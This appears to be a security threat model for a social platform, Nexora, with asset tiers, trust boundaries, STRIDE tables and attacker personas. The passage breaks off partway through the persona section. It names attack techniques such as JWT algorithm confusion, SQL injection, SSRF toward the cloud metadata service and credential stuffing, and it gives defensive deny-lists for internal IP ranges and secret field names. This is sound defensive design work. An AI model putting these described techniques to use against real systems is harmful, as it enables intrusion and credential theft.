# Nexora — Threat Model

> Engineering security design for the Nexora platform.
> Conforms to `docs/architecture/CANONICAL_DECISIONS.md`. Where this document and the
> canonical decisions disagree, the canonical decisions win and this file is a bug.

| Field          | Value                                                                      |
| -------------- | -------------------------------------------------------------------------- |
| Document owner | Cybersecurity Architect                                                    |
| Reviewers      | Backend Lead, Platform/SRE Lead, Trust & Safety Lead, Privacy Engineer     |
| Status         | Active — baseline for Phase 1–6                                            |
| Last reviewed  | 2026-08-27                                                                 |
| Review cadence | Quarterly, and on any change to a trust boundary, auth flow, or datastore  |
| Methodology    | STRIDE per trust boundary + abuse-case driven analysis + attacker personas |

Related documents:

- `docs/security/RBAC_MATRIX.md` — roles, permissions, ABAC guards
- `docs/security/PRIVACY_MODEL.md` — privacy controls, visibility algorithm, data rights
- `docs/moderation/MODERATION_SYSTEM.md` — abuse handling, enforcement, audit log
- `docs/architecture/CANONICAL_DECISIONS.md` — names, enums, error envelope, tech baseline

---

## 1. Scope

### 1.1 In scope

Everything Nexora builds and operates for Phase 1–6:

| Surface                  | Detail                                                                                           |
| ------------------------ | ------------------------------------------------------------------------------------------------ |
| Mobile clients           | Flutter 3.44 apps, bundle `com.nexora.app` (Android + iOS)                                       |
| Web client               | `apps/web` — Next.js 15 App Router, cookie session + BFF route handlers                          |
| Admin/staff client       | `apps/admin` — Next.js 15, separate deployable, separate cookie domain                           |
| Creator studio           | `apps/creator-studio` — Next.js 15, same session model as web                                    |
| Edge                     | CloudFront + WAF, TLS termination, request id injection, bot rules                               |
| API                      | `backend/api` — Spring Boot 3.4 modular monolith, `/api/v1`                                      |
| Realtime                 | `backend/realtime` — WebSocket gateway, raw JSON frames, Redis pub/sub fan-out                   |
| Workers                  | `backend/workers` — media pipeline, link unfurl, notifications, outbox drain, export/delete jobs |
| Datastores               | PostgreSQL 16 (primary + replica), Redis 7, S3-compatible object storage                         |
| Staff plane              | Admin API surface `/api/v1/admin/**`, `/api/v1/moderation/**`, break-glass paths                 |
| Build & delivery         | GitHub Actions pipelines, Terraform under `infrastructure/terraform`, container images           |
| Third-party integrations | Email (SES/SMTP), SMS (SNS/Twilio), push (FCM/APNs), OAuth (Google/Apple), WebAuthn              |

### 1.2 Out of scope (explicitly)

| Out of scope                                                                                                                                       | Why                                                                         | What we do instead                                                                                                                                            |
| -------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Resisting a well-resourced state-level adversary with legal compulsion, supply-chain implants at the cloud provider, or physical datacentre access | Not achievable for a platform at this stage; claiming it would be dishonest | Design for containment and detection: least privilege, immutable audit, short-lived credentials, encrypted-at-rest storage, documented legal-process handling |
| End-to-end encrypted messaging                                                                                                                     | Not implemented. Canonical decision 10.3                                    | Transport encryption only. See `PRIVACY_MODEL.md#messaging`. No UI copy may imply E2EE                                                                        |
| Client-side integrity against a rooted/jailbroken device                                                                                           | Client is untrusted by definition                                           | All authorization decisions are server-side; attestation is advisory only                                                                                     |
| Formal legal compliance certification (GDPR/DPDP/CCPA sign-off, SOC 2, ISO 27001)                                                                  | Requires counsel and auditors                                               | Engineering controls documented here; legal review list in `PRIVACY_MODEL.md#legal-review`                                                                    |
| Hardware security modules for user data keys                                                                                                       | Cost/complexity at current scale                                            | KMS-managed CMKs with rotation; HSM-backed KMS tier reconsidered at Phase 7                                                                                   |
| DDoS absorption beyond the CDN/WAF tier                                                                                                            | Provider responsibility                                                     | CloudFront + WAF rate rules + origin shielding + autoscaling floor                                                                                            |

### 1.3 Security objectives

1. A user's private data is never returned to a caller the backend has not authorized, even if the UI has a bug.
2. Compromise of one component (a worker, a Redis node, a CDN signing key) does not become compromise of the platform.
3. Every privileged human action against another person's data is attributable, justified, and reviewable.
4. Abuse at volume (bots, scrapers, spam) is expensive for the attacker and cheap for us to detect.
5. We never claim a security property we do not implement.

---

## 2. Assets

Assets are tiered. Tier drives control strength, logging depth, and incident severity.

### 2.1 Tier 0 — platform-fatal

| Asset                                             | Where it lives                                      | Compromise impact                               |
| ------------------------------------------------- | --------------------------------------------------- | ----------------------------------------------- |
| JWT signing private key (RS256)                   | AWS Secrets Manager → in-memory only; never on disk | Full impersonation of any user or staff account |
| CloudFront signed-URL / signed-cookie private key | Secrets Manager, used only by `media` module        | Unrestricted read of all private media          |
| Database master credentials                       | Secrets Manager, rotated; app uses scoped roles     | Total data disclosure and destruction           |
| KMS customer managed keys (RDS, S3, backups)      | AWS KMS, key policy restricts to service roles      | Loss of encryption-at-rest guarantee            |
| CI/CD deploy role (OIDC federated)                | GitHub Actions OIDC → AWS role, no static keys      | Arbitrary code into production                  |
| Terraform state + state lock                      | Encrypted S3 bucket + DynamoDB lock, restricted     | Infrastructure takeover                         |
| `SUPER_ADMIN` credentials                         | Break-glass accounts, hardware MFA, 2-person rule   | Bypass of every product-level control           |

### 2.2 Tier 1 — user-critical

| Asset                                                               | Where it lives                                                          | Compromise impact                                              |
| ------------------------------------------------------------------- | ----------------------------------------------------------------------- | -------------------------------------------------------------- |
| Password hashes (Argon2id)                                          | `auth_credential.password_hash`                                         | Offline cracking → account takeover at scale                   |
| Refresh token family records                                        | `auth_refresh_token` (hashed), Redis for revocation list                | Session hijack, persistence                                    |
| MFA secrets (TOTP), WebAuthn credential public keys + sign counters | `auth_mfa_totp`, `auth_webauthn_credential`                             | MFA bypass                                                     |
| Private messages                                                    | `messaging_message`, `messaging_conversation`                           | Severe privacy harm; not E2EE, so DB access = plaintext access |
| Email addresses, phone numbers                                      | `identity_email`, `identity_phone` (normalized + hashed lookup columns) | Enumeration, phishing, SIM-swap targeting                      |
| Private/audience-restricted posts, stories, media                   | `posts_post`, `stories_story`, S3 private prefix                        | Privacy harm, doxxing risk                                     |
| Precise device/session metadata (IP, UA, device id)                 | `auth_session`, security event log                                      | Deanonymisation, stalking                                      |
| Moderation case contents (reporter identity, evidence)              | `moderation_case`, `moderation_case_evidence`                           | Retaliation against reporters                                  |
| Minor-account signals (age band, age-assurance results)             | `identity_age_assurance`                                                | Child safety harm                                              |

### 2.3 Tier 2 — business-sensitive

| Asset                                                      | Where it lives                                                                                                                                                                 |
| ---------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Aggregate analytics, ranking features, engagement counters | `analytics_*`, Redis counters                                                                                                                                                  |
| Feature flag configuration and rollout state               | `featureflags_flag`, `featureflags_assignment`                                                                                                                                 |
| Immutable audit log                                        | `security_audit_event`, append-only via a `BEFORE UPDATE OR DELETE` trigger. The hash chain and the S3 Object Lock archive are designed but **not yet implemented** — see T-23 |
| Transparency-report source data                            | `moderation_decision`, `moderation_appeal`                                                                                                                                     |
| Source code and infrastructure definitions                 | GitHub, `infrastructure/**`                                                                                                                                                    |

### 2.4 Tier 3 — public by design

Public profiles, `PUBLIC` posts, public community metadata, published transparency reports.
Still protected against **tampering** and **volume scraping**, not against reading.

---

## 3. Trust boundaries

Six boundaries. Each is a place where the level of trust in the caller changes, and therefore
a place where authentication, authorization, validation, and rate limiting must be re-applied.

| #   | Boundary                                                              | Trust in caller                                    | Enforcement owner                                             |
| --- | --------------------------------------------------------------------- | -------------------------------------------------- | ------------------------------------------------------------- |
| B1  | Untrusted client → Edge (CDN/WAF)                                     | Zero                                               | CloudFront + AWS WAF, `infrastructure/terraform/modules/edge` |
| B2  | Edge → API (`backend/api`)                                            | Authenticated-but-hostile                          | `com.nexora.platform.security.*` filter chain                 |
| B3  | Edge → Realtime (`backend/realtime`)                                  | Authenticated-but-hostile                          | `com.nexora.platform.security.ws.*`                           |
| B4  | API/Realtime → Workers (async, via outbox/queue)                      | Semi-trusted, message may be replayed              | `com.nexora.platform.outbox.*`, worker-side revalidation      |
| B5  | Application → Datastores (PostgreSQL / Redis / S3)                    | Trusted network, least-privilege identity          | Scoped DB roles, Redis ACLs, IAM policies                     |
| B6  | Staff plane (Admin app + `/api/v1/admin/**`, `/api/v1/moderation/**`) | Authenticated staff, potentially malicious insider | RBAC + ABAC + justification + immutable audit                 |

### 3.1 Boundary diagram

```mermaid
flowchart LR
  subgraph Untrusted["Untrusted zone"]
    MOB["Mobile app<br/>Flutter / com.nexora.app"]
    WEB["Web app<br/>Next.js 15 BFF"]
    ADM["Admin app<br/>Next.js 15"]
    BOT["Scrapers / bots /<br/>attacker tooling"]
  end

  subgraph EdgeZone["Edge zone - B1"]
    CF["CloudFront + AWS WAF<br/>TLS 1.2+, X-Request-Id,<br/>bot rules, rate rules"]
    S3PUB["CDN media origin<br/>signed URLs only"]
  end

  subgraph AppZone["Application zone"]
    API["backend/api<br/>Spring Boot 3.4<br/>/api/v1"]
    RT["backend/realtime<br/>WebSocket gateway"]
    WRK["backend/workers<br/>media, unfurl, notify,<br/>outbox, export, delete"]
  end

  subgraph DataZone["Data zone - B5"]
    PG[("PostgreSQL 16<br/>primary + replica")]
    RDS[("Redis 7<br/>cache, counters, pubsub")]
    S3[("S3 buckets<br/>uploads / media")]
  end

  subgraph StaffPlane["Staff plane - B6"]
    ADMAPI["/api/v1/admin/**<br/>/api/v1/moderation/**"]
    AUDIT[("security_audit_event<br/>append-only + Object Lock")]
  end

  MOB -->|B1 TLS| CF
  WEB -->|B1 TLS| CF
  ADM -->|B1 TLS| CF
  BOT -.->|B1 blocked / throttled| CF

  CF -->|"B2 TLS + origin secret<br/>header, Bearer JWT"| API
  CF -->|B3 WSS + JWT in<br/>first frame| RT
  CF --> S3PUB

  API -->|B4 transactional outbox| WRK
  RT -->|B4| WRK
  API --> PG
  API --> RDS
  API -->|presign only| S3
  RT --> RDS
  WRK --> PG
  WRK --> RDS
  WRK --> S3

  ADM -->|B6 staff session,<br/>MFA, justification| ADMAPI
  ADMAPI --> API
  API --> AUDIT
  ADMAPI --> AUDIT

  S3PUB -.->|signed URL,<br/>max 15 min| MOB
```

ASCII fallback (for terminals and diff review):

```
   UNTRUSTED                 EDGE (B1)             APPLICATION            DATA (B5)
+----------------+      +----------------+     +----------------+     +---------------+
| Mobile (Dart)  |      |                |     | backend/api    |     | PostgreSQL 16 |
| Web (Next.js)  |=TLS=>| CloudFront+WAF |=B2=>| /api/v1        |====>| primary+replica|
| Admin (Next.js)|      | X-Request-Id   |     +----------------+     +---------------+
| bots/scrapers  |      | rate + bot rl  |=B3=>| backend/realtime|===>| Redis 7       |
+----------------+      +----------------+     +----------------+     +---------------+
        ^                       |                       | B4                   |
        |                       v                       v                      v
        |               +----------------+     +----------------+     +---------------+
        +--signed URL---| S3 media origin|<====| backend/workers|====>| S3 uploads    |
           (<=15 min)   +----------------+     +----------------+     +---------------+

                        STAFF PLANE (B6)
              +--------------------------------------------+
              | apps/admin -> /api/v1/admin/**             |
              |            -> /api/v1/moderation/**        |
              | staff session + MFA + justification        |
              | every action -> security_audit_event        |
              |                (append-only, Object Lock)   |
              +--------------------------------------------+
```

### 3.2 Boundary control summary

| Boundary | Authentication                                                         | Authorization                                                              | Input validation                                            | Rate limiting                                                                       | Logging                                                         |
| -------- | ---------------------------------------------------------------------- | -------------------------------------------------------------------------- | ----------------------------------------------------------- | ----------------------------------------------------------------------------------- | --------------------------------------------------------------- |
| B1       | None (anonymous allowed)                                               | WAF rules only                                                             | Header/size/method allowlist                                | WAF rate-based rules per IP and per JA4 fingerprint                                 | Edge access logs → S3, 90 days                                  |
| B2       | Bearer access JWT (RS256) or web BFF session→JWT exchange              | RBAC + ABAC per endpoint                                                   | Bean Validation + explicit DTO records, deny unknown fields | `platform.ratelimit` token bucket in Redis, per identity + per IP + per route class | Structured JSON with `requestId`, `actorId`, route, decision    |
| B3       | JWT in first frame within 5 s, else close 4401                         | Channel subscription guard per channel type                                | Frame schema validation, 32 KiB frame cap                   | Per-connection frame budget, per-user connection cap (5)                            | Connection lifecycle + subscription decisions                   |
| B4       | Internal — message carries `actorId` but worker re-authorizes          | Worker recomputes authorization from DB state                              | Envelope schema version check                               | Per-queue concurrency + per-tenant fairness                                         | Job start/end, retry count, terminal failure                    |
| B5       | IAM role / DB role / Redis ACL user                                    | Least-privilege grants, no `SUPERUSER` app role                            | Parameterized statements only                               | Connection pool caps, statement timeout                                             | `pgaudit` on DDL + role changes; S3 data events                 |
| B6       | Staff session + MFA (WebAuthn preferred) + step-up for sensitive reads | RBAC + ABAC + `JustificationProvided` + `TwoPersonApproval` where required | Same as B2 plus case-binding checks                         | Stricter buckets; per-moderator review-rate caps                                    | Immutable audit event per action, with target and justification |

---

## 4. STRIDE analysis per boundary

Legend for **Residual**: `L` low, `M` medium, `H` high — after the listed mitigation.

### 4.1 B1 — Untrusted client → Edge

| STRIDE                 | Threat                                                                                                     | Mitigation                                                                                                                                                                                                                           | Residual |
| ---------------------- | ---------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | -------- |
| Spoofing               | Client forges `X-Request-Id`, `X-Forwarded-For`, or `X-Nexora-*` headers to poison logs or bypass IP rules | Edge strips and regenerates `X-Forwarded-For`; `X-Request-Id` accepted only if it matches `^[A-Za-z0-9_-]{8,64}$` else replaced; `X-Nexora-*` are treated as advisory telemetry and never as authorization input                     | L        |
| Tampering              | Response injection / cache poisoning via unkeyed request headers                                           | Cache key includes path + normalized query allowlist + `Accept-Language`; `Vary` is explicit; no user-specific response is cacheable (`Cache-Control: private, no-store` on `/api/v1/**`)                                            | L        |
| Repudiation            | Attacker denies actions; edge logs lack correlation                                                        | Edge log includes generated `requestId`, TLS fingerprint, ASN, and is joined to API logs on `requestId`                                                                                                                              | L        |
| Information disclosure | TLS downgrade, missing HSTS, verbose origin errors surfaced at edge                                        | TLS 1.2 minimum with modern cipher suite policy, HSTS `max-age=63072000; includeSubDomains; preload`, custom error responses at edge, origin error bodies pass through unchanged only for `/api/v1/**` (already sanitized envelopes) | L        |
| Denial of service      | Volumetric flood, slowloris, expensive-path hammering                                                      | WAF rate-based rules (see §9.3), CloudFront absorption, origin shield, request timeout 30 s, body size cap 1 MiB for JSON routes                                                                                                     | M        |
| Elevation of privilege | Direct-to-origin access bypassing WAF                                                                      | Origin ALB security group accepts only CloudFront prefix list; origin verifies a secret custom header injected by CloudFront and rotated quarterly; direct-origin DNS not published                                                  | L        |

### 4.2 B2 — Edge → API

| STRIDE                 | Threat                                                                                                        | Mitigation                                                                                                                                                                                                                                                | Residual |
| ---------------------- | ------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| Spoofing               | Forged/replayed JWT; algorithm confusion (`alg: none`, HS256 with public key); token from another environment | RS256 only, algorithm pinned in `JwtVerifier` allowlist; `iss`/`aud` verified against `NEXORA_JWT_ISSUER`/`NEXORA_JWT_AUDIENCE`; `kid` must resolve in the active JWKS; 15-minute access TTL; refresh rotation with family reuse detection                | L        |
| Spoofing               | Session fixation / cookie theft on web BFF                                                                    | Session cookie `HttpOnly; Secure; SameSite=Lax; Path=/`, rotated on login and privilege change, bound to a device id hash, encrypted with `NEXORA_WEB_SESSION_SECRET`                                                                                     | L        |
| Tampering              | Client submits `role`, `verified`, `strikeCount`, `authorId`, `createdAt` in a write payload                  | Request records list only writable fields; Jackson `FAIL_ON_UNKNOWN_PROPERTIES=true`; role/permission always loaded from DB in `PrincipalLoader`; ArchUnit test forbids `role` as a field name in any `*Request` record                                   | L        |
| Tampering              | SQL injection via dynamic sort/filter, search terms, cursor payloads                                          | JPA criteria or named parameters only; sort keys resolved through an enum allowlist; cursors are HMAC-signed base64url, rejected if signature fails; no string concatenation of SQL (Semgrep rule `nexora-no-sql-concat`)                                 | L        |
| Repudiation            | Actor denies a mutation; no idempotent trace                                                                  | `Idempotency-Key` required on unsafe writes; request log records `actorId`, route, `requestId`, outcome; privileged actions additionally write `security_audit_event`                                                                                     | L        |
| Information disclosure | Over-fetching DTOs leaking private fields; existence leaks via 403 vs 404; stack traces                       | Response records are hand-written per audience (`PostPublicResponse` vs `PostOwnerResponse`); `ProblemMapper` returns 404 for unauthorized reads of private resources; 5xx bodies carry only `code`, `message`, `requestId`                               | M        |
| Information disclosure | Enumeration through differential responses and timing                                                         | Uniform responses on auth and lookup endpoints, constant-work password verification for unknown users, lookup endpoints return boolean-with-delay rather than resource shape                                                                              | M        |
| Denial of service      | Expensive queries, unbounded page size, ReDoS, JSON bomb                                                      | `limit` capped at 50 (default 20), statement timeout 3 s for read paths, request body cap 1 MiB, Jackson depth/size limits, no backtracking regex on user input (linear scanners only)                                                                    | M        |
| Elevation of privilege | Endpoint missing an authorization annotation; guard forgotten                                                 | Deny-by-default: `platform.security` rejects any `@RestController` method without either `@PermitAnonymous` or a `@RequiresPermission`/`@RequiresGuard`; enforced at startup by `EndpointAuthorizationCoverageTest` (fails the build, not just a warning) | L        |

### 4.3 B3 — Edge → Realtime

| STRIDE                 | Threat                                                                                     | Mitigation                                                                                                                                                                                                                             | Residual |
| ---------------------- | ------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| Spoofing               | Unauthenticated socket, or JWT reused after logout                                         | `AUTH` frame required within 5 s or close code 4401; token checked against Redis revocation set on connect and re-checked every 60 s; server closes 4401 on revocation                                                                 | L        |
| Tampering              | Client sends frames claiming another `senderId`, or forges typing/read receipts for others | Sender identity is taken from the connection principal, never from the frame; frame `senderId` field is rejected outright                                                                                                              | L        |
| Repudiation            | Message provenance disputed                                                                | Every accepted frame that mutates state routes through the `messaging` module API, which persists with server-assigned UUIDv7 and `occurredAt`                                                                                         | L        |
| Information disclosure | Subscribing to `conversation:{id}` or `user:{id}` channels you are not a member of         | `ChannelSubscriptionGuard` maps channel pattern → guard: `conversation:*` → `IsConversationMember`, `user:*` → `IsSelf`, `community:*` → `IsCommunityMember`, `presence:*` → `PrivacySettingPermits(privacy.online_status.visibility)` | L        |
| Denial of service      | Connection flood, giant frames, subscription explosion                                     | Max 5 concurrent connections per user and 20 per IP, 32 KiB frame cap, 100 subscriptions per connection, 20 frames/s per connection then close 4429, idle ping/pong with 60 s timeout                                                  | M        |
| Elevation of privilege | Using realtime to trigger admin/moderation actions                                         | Realtime accepts only a fixed frame-type allowlist (`AUTH`, `SUB`, `UNSUB`, `PING`, `MSG_SEND`, `TYPING`, `READ`); no admin verbs exist on this transport                                                                              | L        |

### 4.4 B4 — API/Realtime → Workers

| STRIDE                 | Threat                                                                 | Mitigation                                                                                                                                                                                                                                                                                                                                            | Residual |
| ---------------------- | ---------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| Spoofing               | Forged job injected into the outbox/queue                              | Jobs are written only inside the same DB transaction as the state change (`platform_outbox_event`); the workers' DB role has `INSERT` denied on the outbox table                                                                                                                                                                                      | L        |
| Tampering              | Job payload edited to point at another user's resource                 | Worker treats the payload as a _pointer_, not as truth: it reloads the aggregate by id and re-evaluates authorization/visibility before acting                                                                                                                                                                                                        | L        |
| Repudiation            | Unclear which job mutated data                                         | Each job logs `eventId`, `correlationId`, attempt number; derived writes carry `sourceEventId`                                                                                                                                                                                                                                                        | L        |
| Information disclosure | Worker logs message bodies, emails, or signed URLs                     | `platform.logging.Redactor` masks a deny-list of field names (`password`, `token`, `secret`, `authorization`, `email`, `phone`, `body`, `signature`, `url`) before serialization; unit-tested                                                                                                                                                         | M        |
| Information disclosure | SSRF in link unfurl worker reaching metadata service or internal hosts | Dedicated egress: unfurl runs in a subnet whose NAT allows only ports 80/443, IMDSv2 enforced with hop limit 1, DNS resolution result checked against an IP deny-list (RFC1918, loopback, link-local `169.254.0.0/16`, CGNAT, IPv6 ULA), re-checked after every redirect, max 3 redirects, 5 s timeout, 512 KiB response cap, HTML-only content types | M        |
| Denial of service      | Poison message retry storm; decompression bombs; ffmpeg pathologies    | Exponential backoff with jitter, max 5 attempts then dead-letter, per-queue concurrency caps, image dimension/pixel-count pre-check before decode, `ffmpeg` run with `-t` duration cap in a memory- and CPU-limited container, 120 s hard kill                                                                                                        | M        |
| Elevation of privilege | Worker holding broader DB/S3 rights than needed                        | Separate IAM role and DB role per worker family; media worker can write only the `media/` prefix; export worker can write only the `exports/` prefix; no worker has `DELETE` on `security_audit_event`                                                                                                                                                | L        |

### 4.5 B5 — Application → Datastores

| STRIDE                 | Threat                                                                           | Mitigation                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | Residual |
| ---------------------- | -------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| Spoofing               | Stolen DB credential used from outside the VPC                                   | RDS is private-subnet only, no public IP; SG allows only app/worker SGs; IAM DB auth for human access with 15-minute tokens                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | L        |
| Tampering              | Direct UPDATE of `role`, `strike_count`, or audit rows                           | Two database-level controls on `security_audit_event`. **Grants:** the application connects as `nexora_api`, a non-owner member of `nexora_app`, which holds `INSERT`/`SELECT` only on the table and on every partition (V1050; new partitions are narrowed by the `SECURITY DEFINER` provisioning function); Flyway alone uses the owner. **Trigger:** `BEFORE UPDATE OR DELETE` raises for every role, the owner included, verified behaviourally by `scripts/verify-schema.sh`. The grant layer binds only where the deployment injects the non-owner login — at startup the API logs which is in force and exports `nexora_db_app_role_privileged` (1 = owner/UPDATE-capable, alert on it); production switches with `use_dedicated_database_role` after the bootstrap in `docs/operations/DATABASE_ACCESS.md` §2.3. The same grants make `privacy_consent_record` and `featureflags_config_history` insert-only and `moderation_decision` undeletable for the application. Role changes go only through the `admin` module service, which writes an audit event in the same transaction | L        |
| Repudiation            | Untraceable schema or grant change                                               | `pgaudit` logs DDL and role statements; Flyway migrations are the only sanctioned DDL path and are reviewed in PR; drift detector job compares live schema to migration head                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | L        |
| Information disclosure | Snapshot/backup exfiltration; Redis holding plaintext PII; S3 bucket made public | RDS + snapshots encrypted with KMS CMK, snapshot sharing denied by SCP; Redis is TLS + AUTH, stores only ids/counters/opaque blobs and never message bodies or emails; all buckets have Block Public Access on, bucket policy denies `s3:GetObject` without a valid signature                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | M        |
| Denial of service      | Connection exhaustion, runaway query, Redis eviction storm                       | HikariCP max 30 per pod with `leakDetectionThreshold`, `statement_timeout` 3 s (reads) / 10 s (writes), `idle_in_transaction_session_timeout` 30 s, Redis `maxmemory-policy allkeys-lru` with correctness never depending on Redis (canonical decision 10.6)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | M        |
| Elevation of privilege | App role escalating to superuser; Redis `CONFIG`/`SCRIPT` abuse                  | App role is `NOLOGIN`-inherited, non-superuser, no `CREATEROLE`; Redis ACL removes `CONFIG`, `SCRIPT`, `DEBUG`, `FLUSHALL`, `KEYS` from the app user                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         | L        |

### 4.6 B6 — Staff plane

| STRIDE                 | Threat                                                                    | Mitigation                                                                                                                                                                                                                                                                                                                               | Residual |
| ---------------------- | ------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- |
| Spoofing               | Phished staff password reused                                             | MFA mandatory for all staff roles; WebAuthn/passkey required for `TRUST_SAFETY_ADMIN`, `ADMIN`, `SUPER_ADMIN`; TOTP allowed for `SUPPORT`/`MODERATOR`/`ANALYST` until Phase 5, then WebAuthn-only                                                                                                                                        | L        |
| Spoofing               | Session riding from a compromised staff browser                           | Admin app on its own origin and cookie domain, `SameSite=Strict`, 30-minute idle timeout, 8-hour absolute session, step-up re-auth (`StepUpRecent(15m)`) before any PII read or destructive action                                                                                                                                       | M        |
| Tampering              | Moderator edits a decision record to hide an error                        | Decisions are append-only; a correction is a new decision row referencing `supersedesDecisionId`; UI shows history                                                                                                                                                                                                                       | L        |
| Repudiation            | Staff denies viewing a user's data                                        | Every staff read of another person's non-public data emits `security_audit_event` with `actorId`, `targetUserId`, `caseId`, `justification`, `fieldsAccessed`; reads without a `caseId` are only possible for roles that hold `admin:user:read` and are flagged in the weekly access review                                              | L        |
| Information disclosure | Insider browsing DMs, celebrity accounts, or an ex-partner's profile      | DM access requires an open case created by a participant report on that specific conversation, and exposes only the reported window (see `MODERATION_SYSTEM.md#moderator-access`); high-profile accounts are on a `sensitive_account` watchlist that pages Security on any staff read; anomaly job flags volume/entropy outliers nightly | M        |
| Information disclosure | Bulk export from the admin UI                                             | No bulk export endpoint exists for user PII; `analytics:*` returns aggregates with a minimum bucket size of 25; CSV export capped at 1 000 rows and itself audited                                                                                                                                                                       | M        |
| Denial of service      | Staff action mass-suspending accounts                                     | Bulk enforcement is capped at 50 targets per request, requires `moderation:bulk:execute` (SENIOR_MODERATOR+), and any bulk action over 200 accounts in 24 h requires `TwoPersonApproval`                                                                                                                                                 | L        |
| Elevation of privilege | Staff granting themselves a higher role; MODERATOR reaching billing/infra | Self-role-change is denied by `IsNotSelf` on `admin:role:grant`; role grants require `ADMIN` and are audited; permission catalogue has no billing/infrastructure permission mapped to any T&S role (see `RBAC_MATRIX.md#explicit-deny`)                                                                                                  | L        |
| Elevation of privilege | `SUPER_ADMIN` misuse                                                      | Break-glass only: accounts are normally disabled, activation requires a second `ADMIN`/`SUPER_ADMIN` approval, every action requires a justification string, sessions are 60 minutes maximum, and all activity is streamed to a separate account's log sink                                                                              | M        |

---

## 5. Attacker personas

Personas exist so that a design review can ask a concrete question: _"does this change make life
easier for persona P3?"_ Each persona lists capability, motivation, the signals they generate,
and the controls that specifically target them.

### 5.1 P1 — Opportunistic scraper

| Field             | Value                                                                                                                                                                                                                                                                                    |
| ----------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | Cloud VMs, residential proxy pool, headless browsers, mobile API replay from a reverse-engineered client                                                                                                                                                                                 |
| Motivation        | Build a dataset of profiles/posts for resale, LLM training, or a competing product                                                                                                                                                                                                       |
| Skill             | Medium. Will read our API responses carefully and follow cursors                                                                                                                                                                                                                         |
| Cost tolerance    | Low. Moves on when cost per record rises                                                                                                                                                                                                                                                 |
| Signals           | High read/write ratio, near-zero engagement actions, sequential cursor walks, uniform inter-request timing, breadth-first profile traversal, absent or synthetic `X-Nexora-Device-Id` reuse                                                                                              |
| Targeted controls | Cursor HMAC binding to the authenticated principal; per-identity read budgets on list endpoints; `X-Robots-Tag` and privacy-setting-aware indexing; `search_engine_indexing` setting honoured in SSR; graph-traversal budget (see T-15); WAF bot control; anomalous-reader detection job |
| Accepted residual | A determined scraper can still collect public data slowly. We optimise for making _bulk_ collection detectable, not impossible                                                                                                                                                           |

### 5.2 P2 — Credential stuffer

| Field             | Value                                                                                                                                                                                                                                                                                                                                                                                             |
| ----------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | Combo lists of leaked credentials, proxy rotation, CAPTCHA-solving services, OTP-relay phishing kits                                                                                                                                                                                                                                                                                              |
| Motivation        | Resell accounts, run spam/scams from aged accounts, extract private media                                                                                                                                                                                                                                                                                                                         |
| Skill             | Medium-high tooling, low creativity                                                                                                                                                                                                                                                                                                                                                               |
| Signals           | Many distinct usernames from few IP/ASN clusters, high failure ratio, absence of prior device fingerprint, login attempts without prior client bootstrap call                                                                                                                                                                                                                                     |
| Targeted controls | Argon2id with tuned parameters; per-account and per-IP throttling with progressive delay; breached-credential check on signup and password change (k-anonymity prefix API, hashes never leave the process in full); device-recognition step-up; mandatory re-auth for sensitive operations; passkey promotion; new-device email/push notification; session-family invalidation on password change |
| Accepted residual | Individually weak passwords on accounts that decline MFA remain crackable. We reduce blast radius, not the underlying user choice                                                                                                                                                                                                                                                                 |

### 5.3 P3 — Spam / bot farm

| Field             | Value                                                                                                                                                                                                                                                                                                                                                      |
| ----------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | Bulk phone/email supply, device farms or emulators, template content generators, paid engagement rings                                                                                                                                                                                                                                                     |
| Motivation        | Reach: link spam, crypto/investment scams, follow-for-follow inflation, engagement resale                                                                                                                                                                                                                                                                  |
| Skill             | Medium, highly automated, adapts to our rules within days                                                                                                                                                                                                                                                                                                  |
| Signals           | Registration bursts sharing device/IP/ASN, identical or near-duplicate content (SimHash distance ≤ 3), follow bursts with low reciprocity, high outbound-DM-to-distinct-recipient ratio, new-account link posting, coordinated timing across accounts                                                                                                      |
| Targeted controls | Progressive trust model (see §7.1); phone/email verification gates on reach-granting actions; per-account action budgets that scale with account age and trust; duplicate-content detector; link reputation checks; cluster-level enforcement (bulk actions keyed on device/registration cluster); rate of new-follow decays as unreciprocated ratio grows |
| Accepted residual | Human-operated farms with real devices and real SIMs remain the hardest case; they are handled by moderation, not by rate limits                                                                                                                                                                                                                           |

### 5.4 P4 — Targeted harasser

| Field             | Value                                                                                                                                                                                                                                                                                                                                                                                   |
